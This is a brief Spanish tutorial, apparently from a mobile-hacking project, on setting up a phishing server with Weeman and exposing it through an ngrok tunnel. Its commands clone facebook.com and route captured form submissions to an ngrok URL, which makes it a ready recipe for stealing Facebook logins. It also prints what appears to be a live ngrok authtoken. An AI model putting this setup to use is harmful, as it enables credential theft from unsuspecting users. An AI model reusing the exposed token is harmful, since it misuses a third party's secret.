Weeman y Ngrok son herramientas para realizar ataques de phishing 

Weeman nos facilita tener un servidor HTTP para phishing en Python. Y ngrok garantiza la creación de túneles seguros a un servidor local.

### Instalacion de Ngrok (Multiplataforma)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/3.png)

En Windows:

Descargar y descomprimir el archivo zip, y ejecutar por consola:

``````console
ngrok authtoken 3boZuzYYwg1GJwNSp5EEE_6bwZHof7d6Mhwam96dyx7

//ngrok http 80                    //Iniciar el servicio http
ngrok http -bind-tls=true 8080     //Iniciar el servicio https 

``````

Configuracion de Weeman:

``````console
set url https://facebook.com
set action_url xxx_ngrok.io
set port 8080
run
````````






![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/1.png)

